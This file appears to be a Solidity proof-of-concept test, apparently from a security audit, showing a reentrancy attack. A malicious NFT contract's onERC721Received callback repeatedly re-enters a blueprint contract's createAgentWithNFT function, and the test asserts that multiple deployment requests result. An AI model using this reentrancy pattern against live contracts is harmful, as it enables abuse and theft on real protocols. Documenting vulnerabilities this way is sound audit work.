// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReentrantNFT_9112_L01_r2 {
    address public bp;
    bytes32 public pid;
    uint256 public depth;
    uint256 public maxDepth;

    constructor(address _bp, bytes32 _pid, uint256 _max) {
        bp = _bp;
        pid = _pid;
        maxDepth = _max;
    }

    function ownerOf(uint256) external view returns (address) {
        return address(this);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (depth < maxDepth) {
            depth++;
            (bool ok,) = bp.call(
                abi.encodeWithSignature(
                    "createAgentWithNFT(bytes32,string,address,string,uint256)",
                    pid, "proposal", address(0), "https://x", 1
                )
            );
            require(ok, "reentry failed");
        }
        return this.onERC721Received.selector;
    }

    function attack() external {
        (bool ok,) = bp.call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid, "proposal", address(0), "https://x", 1
            )
        );
        require(ok, "attack failed");
    }
}

contract Exploit_9112_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReentrantNFT_9112_L01_r2 nft = new ReentrantNFT_9112_L01_r2(address(blueprint), projectId, 3);
        address attacker = address(nft);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.setNFTContractAddress(attacker);

        nft.attack();

        (, , bytes32[] memory reqs) = blueprint.getProjectInfo(projectId);
        assertGt(reqs.length, 1, "reentrancy did not create multiple deployment requests");
    }
}

